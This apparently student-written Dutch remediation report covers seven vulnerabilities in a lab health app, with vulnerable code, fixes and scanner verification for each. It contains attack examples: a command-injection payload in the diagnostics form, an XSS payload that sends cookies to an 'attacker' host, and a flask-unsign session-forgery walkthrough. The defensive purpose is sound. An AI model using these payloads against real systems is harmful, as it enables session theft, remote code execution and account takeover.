# Remediatierapport — HealthBridge Kwetsbaarheden
**Team:** Burak, Ilkay, Ferre  
**Datum:** december 2026  
**Referentie:** Pipeline-bevindingen + OWASP Top 10 2021

---

## Overzicht bevindingen

| ID | Scanner | Bestand | Kwetsbaarheid | CVSS | Status |
|----|---------|---------|---------------|------|--------|
| F-01 | Semgrep | `app/app.py` (`/diagnostics`) | Command injection / RCE (CWE-78) | 9.8 | Open |
| F-02 | ZAP + Semgrep | `app/app.py` + templates | Reflected & stored XSS (CWE-79) | 8.8 | Open |
| F-03 | Semgrep + Gitleaks | `app/app.py` | Hardcoded Flask secret_key (CWE-798) | 7.5 | Open |
| F-04 | Manueel | `app/app.py` | Session-cookie zonder HttpOnly (CWE-1004) | 6.5 | Open |
| F-05 | Manueel | `app/init_db.sql` | Zwakke wachtwoord-hashing: ongezouten MD5 (CWE-916) | 7.5 | Open |
| F-06 | Checkov | `infrastructure/bicep/` | Key Vault soft delete uit + App Service zonder HTTPS-only | 7.5 | Open |
| F-07 | Manueel | `infrastructure/bicep/main.bicep` | Managed Identity Contributor-rol op RG (T1078.004) | 8.8 | Open |

---

## F-01 — Command injection / RCE (CWE-78, OWASP A03)

### Kwetsbare code
```python
# app.py — /diagnostics
host = request.form.get('host', '')
output = subprocess.check_output("getent hosts " + host, shell=True, ...)
```

### Aanval
```
host: localhost; python3 -c "import sqlite3;print(...users...)"
→ shell voert uit:  getent hosts localhost; python3 -c "..."
→ Remote code execution → broncode uitgelezen (`cat app.py` → hardcoded secret) en
  desgewenst de volledige users-tabel gedumpt
```
Handmatig reproduceerbaar via `/diagnostics`; zie [`MITM_DEMO.md`](../red-team/tools/MITM_DEMO.md).

### Geremiatieerde code
```python
import subprocess, re
host = request.form.get('host', '')
if not re.fullmatch(r'[A-Za-z0-9.\-]{1,253}', host):   # input-allowlist
    abort(400)
# Geen shell: argumentlijst voorkomt command injection
output = subprocess.run(["getent", "hosts", host],
                        capture_output=True, text=True, timeout=10).stdout
```

### Verificatie
- Semgrep vindt geen `subprocess ... shell=True` met invoer meer → job groen
- De geïnjecteerde commando's leveren geen output meer terug → RCE geblokkeerd

---

## F-02 — Reflected & stored XSS (CWE-79, OWASP A03)

### Kwetsbare code
```python
# app.py — reflected: msg op /login
render_template('login.html', msg=request.args.get('msg', ''))
```
```jinja
{# login.html / notes.html / dashboard.html — invoer zonder escaping #}
{{ msg | safe }}        {{ n[1] | safe }}        {{ announcement | safe }}
```

### Aanval
```
/login?msg=<script>new Image().src='http://attacker/steal?c='+document.cookie</script>
→ script voert uit in de browser van het slachtoffer
→ session-cookie (zonder HttpOnly, zie F-04) wordt geëxfiltreerd → sessieovername
```
Zie `red-team/tools/live_capture.py`.

### Geremiatieerde code
```jinja
{# Verwijder | safe — Jinja escapet dan automatisch #}
{{ msg }}   {{ n[1] }}   {{ announcement }}
```
```python
# Verdediging in de diepte: Content-Security-Policy-header
@app.after_request
def set_csp(resp):
    resp.headers['Content-Security-Policy'] = "default-src 'self'; script-src 'self'"
    return resp
```

### Verificatie
- ZAP vindt geen *Cross Site Scripting (Reflected)* meer → job groen
- `live_capture.py` vangt geen cookie meer op → sessieovername geblokkeerd

---

## F-03 — Hardcoded Flask secret_key (CWE-798, OWASP A02)

### Kwetsbare code
```python
# app.py:16
app.secret_key = 'healthbridge2024'
```

### Aanval — Flask Session Forgery
```bash
# Stap 1: log in als normale gebruiker → kopieer sessiecookie uit browser
# Stap 2: decodeer de sessie
pip install flask-unsign
flask-unsign --decode --cookie '<jouw_cookie>'
# Output: {"user": "dr.peeters", "_fresh": true}

# Stap 3: forge een admin-sessie met het gestolen secret
flask-unsign --sign --secret 'healthbridge2024' --cookie '{"user": "admin", "_fresh": true}'
# Output: eyJfdXNlciI6ICJhZG1pbiJ9...

# Stap 4: plak de geforgede cookie in de browser (DevTools → Application → Cookies)
# Resultaat: je bent nu ingelogd als admin zonder wachtwoord
```

### Geremiatieerde code
```python
import os
app.secret_key = os.environ.get('FLASK_SECRET_KEY')
if not app.secret_key:
    raise RuntimeError("FLASK_SECRET_KEY niet ingesteld — start de app niet zonder secret")
```

Sla de waarde op in Azure Key Vault en inject via App Service environment variables.

### Verificatie
Na de fix:
- Gitleaks vindt geen hardcoded secret meer → job groen
- Semgrep vindt geen `hardcoded-flask-secret` meer → job groen
- Session forgery is niet meer mogelijk (secret is onbekend voor aanvaller)

---

## F-04 — Session-cookie zonder HttpOnly (CWE-1004, OWASP A05)

### Kwetsbare code
```python
# app.py
app.config['SESSION_COOKIE_HTTPONLY'] = False   # cookie leesbaar via document.cookie
```
Zonder HttpOnly kan de XSS-payload (F-02) `document.cookie` uitlezen en exfiltreren.

### Geremiatieerde code
```python
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,   # niet leesbaar voor JavaScript
    SESSION_COOKIE_SECURE=True,     # enkel over HTTPS
    SESSION_COOKIE_SAMESITE='Lax',  # beperkt cross-site verzending
)
```

### Verificatie
- `document.cookie` bevat de sessie niet meer → XSS kan hem niet stelen

---

## F-05 — Zwakke wachtwoord-hashing: ongezouten MD5 (CWE-916, OWASP A02)

### Kwetsbare opslag
```sql
-- init_db.sql — wachtwoorden als ongezouten MD5
INSERT INTO users VALUES ('admin', '0192023a7bbd73250516f069df18b500', 'admin');
```
MD5 is snel en ongezouten → triviaal te kraken met een woordenlijst (`hashcat -m 0`).
De hashes zijn via de command injection (F-01) uit de `users`-tabel te dumpen en vervolgens
offline te kraken. In de demo niet uitgevoerd, maar als risico opgenomen.

### Geremiatieerde code
```python
# Opslag: bcrypt met per-gebruiker salt
import bcrypt
hashed = bcrypt.hashpw(password.encode(), bcrypt.gensalt())

# Login: constant-time verificatie
if bcrypt.checkpw(password.encode(), stored_hash):
    ...
```

### Verificatie
- Een woordenlijst-aanval (`hashcat -m 0`) kraakt de bcrypt-hashes niet binnen redelijke tijd (werkfactor)

---

## F-06 — Key Vault soft delete + App Service HTTPS-only (Checkov)

### F-06a — Key Vault soft delete (CKV_AZURE_131)

### Probleem
Key Vault heeft `enableSoftDelete: false` → als een aanvaller secrets verwijdert, zijn ze permanent weg en niet herstelbaar.

### Fix in Bicep
```bicep
resource keyVault 'Microsoft.KeyVault/vaults@2023-07-01' = {
  properties: {
    enableSoftDelete: true          // herstelperiode van 90 dagen
    enablePurgeProtection: true     // voorkomt definitief verwijderen
    softDeleteRetentionInDays: 90
  }
}
```

---

### F-06b — App Service zonder HTTPS-only (CKV_AZURE_189)

### Probleem
App Service staat HTTP toe → credentials kunnen in plaintext worden onderschept.

### Fix in Bicep
```bicep
resource webApp 'Microsoft.Web/sites@2023-01-01' = {
  properties: {
    httpsOnly: true
  }
}
```

---

## F-07 — Managed Identity Contributor-rol (manueel, T1078.004)

### Probleem
```
Rol: Contributor
Scope: /subscriptions/.../resourcegroups/healthbridge-lab-rg
```
Een aanvaller met het Managed Identity token kan nieuwe resources aanmaken, bestaande verwijderen, en backdoors installeren.

### Fix
```bicep
// In plaats van Contributor (volledig beheer):
var roleDefinitionId = 'b24988ac-6180-42a0-ab88-20f7382dd24c' // Contributor

// Gebruik een custom rol of minimale built-in rol:
var roleDefinitionId = 'acdd72a7-3385-48ef-bd42-f606fba81ae7' // Reader
// + specifieke data-rollen per resource waar nodig:
// - Key Vault Secrets User (voor secrets lezen)
// - Storage Blob Data Reader (voor blob-toegang)
// - AcrPull (voor container registry — al correct)
```

---

## Impact van remediatie op de pipeline

| Voor fix | Na fix |
|----------|--------|
| Gitleaks: FAIL | Gitleaks: PASS |
| Semgrep: FAIL (command injection + hardcoded secret + `\| safe`) | Semgrep: PASS |
| Trivy: PASS | Trivy: PASS |
| ZAP: FAIL (reflected XSS) | ZAP: PASS |
| Checkov: FAIL | Checkov: PASS |
| **Security gate: GEBLOKKEERD** | **Security gate: DEPLOYMENT TOEGESTAAN** |

Dit is de DevSecOps-filosofie in de praktijk: de pipeline detecteert kwetsbaarheden automatisch en blokkeert deployment totdat de code veilig is.
